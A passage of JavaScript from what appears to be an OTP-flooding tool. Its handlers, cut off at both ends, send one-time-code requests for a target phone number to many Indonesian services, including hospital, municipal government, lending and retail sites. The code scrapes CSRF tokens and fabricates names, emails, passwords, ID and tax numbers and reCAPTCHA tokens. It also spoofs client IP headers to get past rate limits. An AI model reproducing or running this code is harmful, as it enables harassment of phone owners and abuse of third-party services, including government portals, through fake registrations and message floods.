                name: 'BUNDA SEMARANG',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let phoneNumber;
                    if (raw.startsWith('0')) {
                        phoneNumber = raw;
                    } else if (raw.startsWith('62')) {
                        phoneNumber = '0' + raw.substring(2);
                    } else {
                        phoneNumber = '0' + raw;
                    }

                    let cookieJar = '';
                    let token = '';

                    const loginResp = await fetchApi('http://pendaftaran.bundasemarang.co.id/pendaftaran-online/login', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.google.com/',
                            'user-agent': profile.userAgent
                        }
                    });

                    cookieJar = parseCookies(loginResp, cookieJar, false);

                    const html = await loginResp.text();
                    let tokenMatch = html.match(/<input[^>]*id="a"[^>]*value="([^"]+)"/);
                    if (!tokenMatch) {
                        tokenMatch = html.match(/<input[^>]*name="_token"[^>]*value="([^"]+)"/);
                    }
                    if (tokenMatch) {
                        token = tokenMatch[1];
                    }

                    const formData = new URLSearchParams();
                    formData.append('_token', token);
                    formData.append('nohp', phoneNumber);

                    return fetchApi('http://pendaftaran.bundasemarang.co.id/pendaftaran-online/reqOTP', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'origin': 'http://pendaftaran.bundasemarang.co.id',
                            'referer': 'http://pendaftaran.bundasemarang.co.id/pendaftaran-online/login',
                            'user-agent': profile.userAgent,
                            'x-requested-with': 'XMLHttpRequest',
                            'cookie': cookieJar
                        },
                        body: formData.toString()
                    });
                }, (data) => data?.success === true)
            },

            // PLASGOS
            {
                name: 'PLASGOS',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = '0' + raw.substring(2);
                    } else if (raw.startsWith('0')) {
                        formattedPhone = raw;
                    } else {
                        formattedPhone = '0' + raw;
                    }

                    let cookies = {};
                    let fingerprint = Array.from({ length: 32 }, () =>
                        '0123456789abcdef' [Math.floor(Math.random() * 16)]
                    ).join('');

                    function updateCookies(resp) {
                        const setCookieHeader = resp.headers.get('set-cookie');
                        if (!setCookieHeader) return;
                        const rawCookies = Array.isArray(setCookieHeader) ? setCookieHeader : [setCookieHeader];
                        rawCookies.forEach(cookieStr => {
                            cookieStr.split(',').forEach(c => {
                                const parts = c.trim().split(';');
                                const [name, value] = parts[0].split('=');
                                if (name && value !== undefined) cookies[name] = value;
                            });
                        });
                    }

                    function getCookieString() {
                        return Object.entries(cookies).map(([k, v]) => `${k}=${v}`).join('; ');
                    }

                    const sessionResp = await fetchApi('https://api.plasgos.co.id/v3.1/sessions', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'fingerprint': fingerprint,
                            'origin': 'https://accounts.plasgos.co.id',
                            'referer': 'https://accounts.plasgos.co.id/',
                            'time-zone': 'Asia/Jakarta',
                            'user-agent': profile.userAgent
                        },
                        body: JSON.stringify({ device_info: {} })
                    });
                    updateCookies(sessionResp);

                    const csrfResp = await fetchApi('https://api.plasgos.co.id/v4/auth/otp/csrf-token', {
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'fingerprint': fingerprint,
                            'origin': 'https://accounts.plasgos.co.id',
                            'referer': 'https://accounts.plasgos.co.id/',
                            'time-zone': 'Asia/Jakarta',
                            'user-agent': profile.userAgent,
                            'cookie': getCookieString()
                        }
                    });
                    updateCookies(csrfResp);

                    const xsrfToken = cookies['XSRF-TOKEN'] || '';

                    const dummyRecaptcha = '0cAFcWeA' +
                        Array.from({ length: 85 }, () =>
                            '0123456789abcdef' [Math.floor(Math.random() * 16)]
                        ).join('');

                    return fetchApi('https://api.plasgos.co.id/v4/auth/otp/request/whatsapp', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'fingerprint': fingerprint,
                            'origin': 'https://accounts.plasgos.co.id',
                            'referer': 'https://accounts.plasgos.co.id/',
                            'time-zone': 'Asia/Jakarta',
                            'user-agent': profile.userAgent,
                            'x-csrf-token': xsrfToken,
                            'cookie': getCookieString()
                        },
                        body: JSON.stringify({
                            phone_number: formattedPhone,
                            token_recaptcha: dummyRecaptcha
                        })
                    });
                }, (data) => data?.success === true)
            },

            // ERP360
            {
                name: 'ERP360',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    if (raw.startsWith('0')) {
                        raw = raw.substring(1);
                    } else if (raw.startsWith('62')) {
                        raw = raw.substring(2);
                    }

                    const randomName = generateRandomFullName();
                    const randomEmail = generateRandomEmail();

                    const formData = new URLSearchParams();
                    formData.append('handphone', raw);
                    formData.append('name', randomName);
                    formData.append('email', randomEmail);

                    return fetchApi('https://www.properti.erp360.id/waba/wcf/WebService.asmx/sendVerificationCodeV1', {
                        method: 'POST',
                        headers: {
                            'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'Accept': 'text/plain, */*; q=0.01',
                            'X-Requested-With': 'XMLHttpRequest',
                            'Origin': 'https://www.properti.erp360.id',
                            'Referer': 'https://www.properti.erp360.id/waba/register',
                            'User-Agent': profile.userAgent
                        },
                        body: formData.toString()
                    });
                }, (data) => data === 1 || data === '1')
            },

            // INTERNETRAKYAT
            {
                name: 'INTERNETRAKYAT',
                handler: createApiHandler(async () => {
                    let cleanPhoneNumber = cleanPhone.replace(/\D/g, '');
                    if (cleanPhoneNumber.startsWith('62')) {
                        cleanPhoneNumber = '0' + cleanPhoneNumber.substring(2);
                    }
                    if (!cleanPhoneNumber.startsWith('0')) {
                        cleanPhoneNumber = '0' + cleanPhoneNumber;
                    }

                    const apiKey = "280999!FTTH";

                    return fetchApi('https://internetrakyat.id/api/app/auth/send-otp-register', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://internetrakyat.id',
                            'referer': 'https://internetrakyat.id/auth/register',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'x-api-key': apiKey
                        },
                        body: JSON.stringify({
                            phone_number: cleanPhoneNumber
                        })
                    });
                }, (data) => data?.statusCode === 200 && data?.message === "OTP terkirim")
            },

            // OYOOS
            {
                name: 'OYOOS',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    let countryCode = '+62';
                    if (raw.startsWith('62')) {
                        formattedPhone = raw.substring(2);
                    } else if (raw.startsWith('0')) {
                        formattedPhone = raw.substring(1);
                    } else {
                        formattedPhone = raw;
                    }

                    let cookieJar = '';

                    const updateCookies = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);
                    };

                    const getCookieString = () => cookieJar;

                    const homeResp = await fetchApi('https://www.oyoos.com/', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9',
                            'accept-language': getRandomAcceptLanguage(),
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(homeResp);

                    const signupResp = await fetchApi('https://www.oyoos.com/propertyOnboard/sign_up', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.oyoos.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'cookie': getCookieString()
                        }
                    });
                    updateCookies(signupResp);

                    const params = new URLSearchParams({
                        phone: formattedPhone,
                        country_code: countryCode,
                        isGuestUser: 'true',
                        nod: '4',
                        devise_role: 'Owner_Portal_User'
                    });

                    return fetchApi('https://www.oyoos.com/hms_ms/api/v1/users/generate_otp?' + params.toString(), {
                        headers: {
                            'accept': 'application/json',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'httpxoyolang': 'en',
                            'referer': 'https://www.oyoos.com/propertyOnboard/sign_up',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'x-qid': 'undefined',
                            'cookie': getCookieString()
                        }
                    });
                }, (data) => data?.status === 'correct')
            },

            // SIDEMANG
            {
                name: 'SIDEMANG',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = raw;
                    } else if (raw.startsWith('0')) {
                        formattedPhone = '62' + raw.substring(1);
                    } else {
                        formattedPhone = '62' + raw;
                    }

                    let cookieJar = '';

                    const updateCookies = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);
                    };

                    const getCookieString = () => cookieJar;

                    const randomName = Array.from({ length: Math.floor(Math.random() * 4) + 4 }, () =>
                        'abcdefghijklmnopqrstuvwxyz' [Math.floor(Math.random() * 26)]
                    ).join('');
                    const randomEmail = randomName + Math.floor(Math.random() * 900 + 100) + '@gmail.com';

                    const getResp = await fetchApi('https://sidemang.palembang.go.id/register-otp', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9',
                            'accept-language': getRandomAcceptLanguage(),
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    return fetchApi('https://sidemang.palembang.go.id/api/users/register/send-otp', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://sidemang.palembang.go.id',
                            'referer': 'https://sidemang.palembang.go.id/register-otp',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'cookie': getCookieString()
                        },
                        body: JSON.stringify({
                            phoneNumber: formattedPhone,
                            email: randomEmail
                        })
                    });
                }, (data) => data?.otpDispatched === true)
            },

            // ACC
            {
                name: 'ACC',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = raw;
                    } else if (raw.startsWith('0')) {
                        formattedPhone = '62' + raw.substring(1);
                    } else {
                        formattedPhone = '62' + raw;
                    }

                    let cookieJar = '';
                    let nextAction = '';

                    const updateCookies = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);
                    };

                    const getCookieString = () => cookieJar;

                    const getResp = await fetchApi('https://www.acc.co.id/register/new-account', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.google.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    nextAction = getResp.headers.get('x-next-action') || getResp.headers.get('next-action');
                    if (!nextAction) {
                        const html = await getResp.text();
                        const match = html.match(/"next-action":"([^"]+)"/);
                        if (match) nextAction = match[1];
                    }
                    if (!nextAction) {
                        nextAction = '7fd7799322a505bdfacd0dcd6cac5aa319e2350972';
                    }

                    const payload = [{
                        user_id: null,
                        action: 'register',
                        send_to: formattedPhone,
                        provider: 'whatsapp'
                    }];

                    return fetchApi('https://www.acc.co.id/register/new-account', {
                        method: 'POST',
                        headers: {
                            'accept': 'text/x-component',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'text/plain;charset=UTF-8',
                            'origin': 'https://www.acc.co.id',
                            'referer': 'https://www.acc.co.id/register/new-account',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'next-action': nextAction,
                            'next-router-state-tree': '["",{"children":["(auth)",{"children":["register",{"children":["new-account",{"children":["__PAGE__",{},null,null]},null,null]},null,null]},null,null]},null,null,true]',
                            'cookie': getCookieString()
                        },
                        body: JSON.stringify(payload)
                    });
                }, (data) => data?.status === true)
            },

            // KPOIN
            {
                name: 'KPOIN',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = '0' + raw.substring(2);
                    } else if (raw.startsWith('0')) {
                        formattedPhone = raw;
                    } else {
                        formattedPhone = '0' + raw;
                    }

                    let cookieJar = '';

                    const updateCookies = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);
                    };

                    const getCookieString = () => cookieJar;

                    const getDateTimeTick = () => {
                        const epochTicks = 621355968000000000;
                        return String(epochTicks + (now().getTime() * 10000));
                    };

                    const getResp = await fetchApi('https://app.kpoin.com/', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.google.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    return fetchApi('https://app.kpoin.com/api/bff/v1/notification/sendotp', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'applicationbrand': '0',
                            'applicationchannel': '901101',
                            'applicationstoreid': '0',
                            'content-type': 'application/json',
                            'datetimetick': getDateTimeTick(),
                            'origin': 'https://app.kpoin.com',
                            'referer': 'https://app.kpoin.com/registration',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'cookie': getCookieString()
                        },
                        body: JSON.stringify({
                            UniqueID: formattedPhone,
                            NotifType: '109104',
                            OtpType: '119103',
                            OtpDigit: 6
                        })
                    });
                }, (data) => data?.status?.code === 200)
            },

            // SIPPADU
            {
                name: 'SIPPADU',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = raw;
                    } else if (raw.startsWith('0')) {
                        formattedPhone = '62' + raw.substring(1);
                    } else {
                        formattedPhone = '62' + raw;
                    }

                    let cookieJar = '';
                    let csrfToken = '';

                    const updateCookies = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);
                    };

                    const getCookieString = () => cookieJar;

                    const fullName = generateRandomFullName();
                    const randomName = fullName.split(' ')[0].toLowerCase();
                    const randomEmail = generateRandomEmail();
                    const randomPassword = generateRandomPassword();
                    const randomKtp = getRandomDigits(16);
                    const randomNpwp = getRandomDigits(16);
                    const randomAlamat = getRandomAddress(10);

                    const getResp = await fetchApi('https://sippadu-sirajin.sidoarjokab.go.id/pendaftaran', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();
                    let csrfMatch = html.match(/<input[^>]*name="_token"[^>]*value="([^"]+)"/);
                    if (!csrfMatch) {
                        csrfMatch = html.match(/<meta[^>]*name="csrf-token"[^>]*content="([^"]+)"/);
                    }
                    if (csrfMatch) csrfToken = csrfMatch[1];

                    return fetchApi('https://sippadu-sirajin.sidoarjokab.go.id/email/account', {
                        method: 'POST',
                        headers: {
                            'Accept': 'application/json, text/javascript, */*; q=0.01',
                            'Accept-Language': getRandomAcceptLanguage(),
                            'Content-Type': 'application/json',
                            'Origin': 'https://sippadu-sirajin.sidoarjokab.go.id',
                            'Referer': 'https://sippadu-sirajin.sidoarjokab.go.id/pendaftaran',
                            'User-Agent': profile.userAgent,
                            'X-Requested-With': 'XMLHttpRequest',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'cookie': getCookieString()
                        },
                        body: JSON.stringify({
                            _token: csrfToken,
                            nama: randomName,
                            email: randomEmail,
                            password: randomPassword,
                            nohp: formattedPhone,
                            noktp: randomKtp,
                            npwp: randomNpwp,
                            jenis_kelamin: 'LAKI-LAKI',
                            kota_asal: 'SIDOARJO',
                            kec_asal: '7',
                            desa_asal: '116',
                            kota_luarsda: '',
                            kec_luar: '',
                            desa_luar: '',
                            alamat: randomAlamat,
                            token_email: ''
                        })
                    });
                }, (data) => data?.status === true)
            },

            // BENGKELMOTOR
            {
                name: 'BENGKELMOTOR',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = '0' + raw.substring(2);
                    } else if (raw.startsWith('0')) {
                        formattedPhone = raw;
                    } else {
                        formattedPhone = '0' + raw;
                    }

                    let cookieJar = '';

                    const updateCookies = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);
                    };

                    const getCookieString = () => cookieJar;

                    const randomWorkshop = getRandomWorkshop(12);
                    const randomName = generateRandomFullName().split(' ')[0].toLowerCase();
                    const randomEmail = generateRandomEmail();
                    const randomPassword = generateRandomPassword();

                    const getResp = await fetchApi('https://bengkelmotor.id/register', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    return fetchApi('https://bengkelmotor.id/api/auth/register', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://bengkelmotor.id',
                            'referer': 'https://bengkelmotor.id/register',
                            'User-Agent': profile.userAgent,
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'cookie': getCookieString()
                        },
                        body: JSON.stringify({
                            workshop_name: randomWorkshop,
                            owner_name: randomName,
                            email: randomEmail,
                            password: randomPassword,
                            phone: formattedPhone
                        })
                    });
                }, (data) => data?.token !== undefined)
            },

            // MOLADIN
            {
                name: 'MOLADIN',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = raw.substring(2);
                    } else if (raw.startsWith('0')) {
                        formattedPhone = raw.substring(1);
                    } else {
                        formattedPhone = raw;
                    }

                    let cookieJar = '';

                    const updateCookies = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);
                    };

                    const getCookieString = () => cookieJar;

                    const randomName = generateRandomFullName().split(' ')[0].toLowerCase();
                    const randomCompany = getRandomCompany(10);
                    const randomLocation = getRandomLocation();

                    const getResp = await fetchApi('https://moladin.com/pendaftaran-partner/', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    return fetchApi('https://moladin.com/wp-json/api/v1/request_otp', {
                        method: 'POST',
                        headers: {
                            'accept': '*/*',
                            'accept-language': getRandomAcceptLanguage(),
                            'content-type': 'application/json',
                            'origin': 'https://moladin.com',
                            'referer': 'https://moladin.com/pendaftaran-partner/',
                            'User-Agent': profile.userAgent,
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'cookie': getCookieString()
                        },
                        body: JSON.stringify({
                            full_name: randomName,
                            whatsapp_number: formattedPhone,
                            location: randomLocation,
                            company_name: randomCompany,
                            company_address: '',
                            leads_type: 'dealer-registration'
                        })
                    });
                }, (data) => data?.success === true && data?.response_code === 200)
            },

            // JEC
            {
                name: 'JEC',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = raw;
                    } else if (raw.startsWith('0')) {
                        formattedPhone = '62' + raw.substring(1);
                    } else if (raw.startsWith('8')) {
                        formattedPhone = '62' + raw;
                    } else {
                        formattedPhone = '62' + raw;
                    }

                    let cookieJar = '';
                    let token = '';
                    let rdr = '';

                    const updateCookies = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);
                    };

                    const getCookieString = () => cookieJar;

                    const getResp = await fetchApi('https://jec.co.id/id', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'referer': 'https://www.google.com/',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent
                        }
                    });
                    updateCookies(getResp);

                    const html = await getResp.text();

                    let tokenMatch = html.match(/<input[^>]*name="_token"[^>]*value="([^"]+)"/);
                    if (tokenMatch) token = tokenMatch[1];

                    let rdrMatch = html.match(/<input[^>]*name="rdr"[^>]*value="([^"]+)"/);
                    if (rdrMatch) rdr = rdrMatch[1];

                    const formData = new URLSearchParams();
                    formData.append('_token', token);
                    formData.append('loginparam', '');
                    formData.append('rdr', rdr);
                    formData.append('mobile', formattedPhone);
                    formData.append('remember_me', '1');
                    formData.append('tos', '1');
                    formData.append('otp[]', '');
                    formData.append('otp[]', '');
                    formData.append('otp[]', '');
                    formData.append('otp[]', '');

                    return fetchApi('https://jec.co.id/id/login-via-otp', {
                        method: 'POST',
                        headers: {
                            'Accept': 'application/json, text/javascript, */*; q=0.01',
                            'Accept-Language': getRandomAcceptLanguage(),
                            'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
                            'Origin': 'https://jec.co.id',
                            'Referer': 'https://jec.co.id/id',
                            'User-Agent': profile.userAgent,
                            'X-Requested-With': 'XMLHttpRequest',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'cookie': getCookieString()
                        },
                        body: formData.toString()
                    });
                }, (data) => data?.type === 'success' && data?.message === 'Berhasil mengirim OTP')
            },

            // ELS
            {
                name: 'ELS',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('62')) {
                        formattedPhone = '0' + raw.substring(2);
                    } else if (raw.startsWith('0')) {
                        formattedPhone = raw;
                    } else {
                        formattedPhone = '0' + raw;
                    }

                    const userAgent = 'Mozilla/5.0 (Linux; Android 10; M2006C3MG) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/107.0.0.0 Mobile Safari/537.36';
                    let cookieJar = '';

                    const updateCookies = (resp) => {
                        cookieJar = parseCookies(resp, cookieJar, true);
                    };

                    const getCookieString = () => cookieJar;

                    const randomName = Array.from({ length: 10 }, () => 'abcdefghijklmnopqrstuvwxyz' [Math.floor(Math.random() * 26)]).join('');

                    const getResp = await fetchApi('https://member.els.id/', {
                        headers: {
                            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                            'accept-language': getRandomAcceptLanguage(),
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'sec-fetch-dest': 'document',
                            'sec-fetch-mode': 'navigate',
                            'sec-fetch-site': 'none',
                            'upgrade-insecure-requests': '1',
                            'user-agent': userAgent
                        }
                    });
                    updateCookies(getResp);

                    return fetchApi('https://member.els.id/api/publics/membership/auth/otp/register/send', {
                        method: 'POST',
                        headers: {
                            'Accept': 'application/json',
                            'Accept-Language': getRandomAcceptLanguage(),
                            'Connection': 'keep-alive',
                            'Content-Type': 'application/json',
                            'Origin': 'https://member.els.id',
                            'Referer': 'https://member.els.id/',
                            'Sec-Fetch-Dest': 'empty',
                            'Sec-Fetch-Mode': 'cors',
                            'Sec-Fetch-Site': 'same-origin',
                            'User-Agent': userAgent,
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'cookie': getCookieString()
                        },
                        body: JSON.stringify({
                            name: randomName,
                            mobilephone: formattedPhone
                        })
                    });
                }, (data) => data?.status === 200)
            },

            // EASYCASH
            {
                name: 'EASYCASH',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    if (raw.startsWith('0')) {
                        formattedPhone = raw;
                    } else if (raw.startsWith('62')) {
                        formattedPhone = '0' + raw.substring(2);
                    } else {
                        formattedPhone = '0' + raw;
                    }


                    const randomIP = () => Array.from({ length: 4 }, () => Math.floor(Math.random() * 256)).join('.');
                    const randomDeviceToken = () => 'and_exp:' + Array.from({ length: 16 }, () => '0123456789abcdef' [Math.floor(Math.random() * 16)]).join('');

                    const blackbox = 'YqdEasyCashID/35313 (Linux; Android 10; samsung SM-G988N; ; EASYCASH_GOOGLEPLAY_ID)';
                    const fakeIP = randomIP();
                    const deviceToken = randomDeviceToken();

                    return fetchApi('https://loan.easycash.id/api/mobile/sendVerificationWithoutCaptcha', {
                        method: 'POST',
                        headers: {
                            'accept': 'application/json, text/plain, */*',
                            'accept-language': getRandomAcceptLanguage(),
                            'blackbox': blackbox,
                            'build': '35313',
                            'clienttype': 'WEB_ANDROID',
                            'content-type': 'application/json',
                            'origin': 'https://loan.easycash.id',
                            'platformtype': 'WEB',
                            'referer': 'https://loan.easycash.id/register-login',
                            'sec-ch-ua': profile.secChUa,
                            'sec-ch-ua-mobile': profile.secChUaMobile,
                            'sec-ch-ua-platform': profile.secChUaPlatform,
                            'user-agent': profile.userAgent,
                            'X-Forwarded-For': fakeIP,
                            'X-Real-IP': fakeIP,
                            'X-Client-IP': fakeIP,
                            'CF-Connecting-IP': fakeIP,
                            'True-Client-IP': fakeIP,
                            'X-Originating-IP': fakeIP,
                            'X-Remote-IP': fakeIP,
                            'X-Remote-Addr': fakeIP,
                            'X-Forwarded-Host': 'loan.easycash.id',
                            'X-Forwarded-Proto': 'https',
                            'yqg-platform-device-token': deviceToken,
                            'yqg-platform-language': 'id',
                            'yqg-platform-sdk-type': 'IDN_YQD',
                            'sec-gpc': '1',
                            'dnt': '1'
                        },
                        body: JSON.stringify({
                            mobileNumber: formattedPhone,
                            notifType: 'WHATSAPP',
                            verificationPurpose: 'REGISTER_OR_LOGIN',
                            coolDownScene: 'H5'
                        })
                    });
                }, (data) => data?.status?.code === 0)
            },

            // PLUANG
            {
                name: 'PLUANG',
                handler: createApiHandler(async () => {
                    let raw = cleanPhone.replace(/\D/g, '');
                    let formattedPhone;
                    let phoneForSig;
                    if (raw.startsWith('62')) {
                        formattedPhone = '+' + raw;
                        phoneForSig = raw.substring(2);
                    } else if (raw.startsWith('0')) {
                        formattedPhone = '+62' + raw.substring(1);
                        phoneForSig = raw.substring(1);
                    } else {
                        formattedPhone = '+62' + raw;
                        phoneForSig = raw;
                    }

                    const generateUUID = () => {
                        return 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, function(c) {
                            const r = Math.random() * 16 | 0;
                            return (c === 'x' ? r : (r & 0x3 | 0x8)).toString(16);
                        });
                    };


                    const requestId = generateUUID();
                    const deviceId = 'web-' + generateUUID();
                    const firebaseId = String(parseInt(generateUUID().replace(/-/g, '').slice(0, 10), 16)) + '.' + String(parseInt(generateUUID().replace(/-/g, '').slice(0, 10), 16));

